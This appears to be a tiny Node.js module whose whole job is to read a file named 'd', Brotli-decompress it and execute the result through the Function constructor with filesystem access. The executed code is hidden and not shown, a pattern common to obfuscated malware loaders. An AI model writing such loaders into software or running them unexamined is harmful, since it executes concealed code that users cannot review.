import fs from'node:fs'
import{brotliDecompressSync as D}from'node:zlib'
Function('fs',D(fs.readFileSync(import.meta.dirname+'/d')))(fs)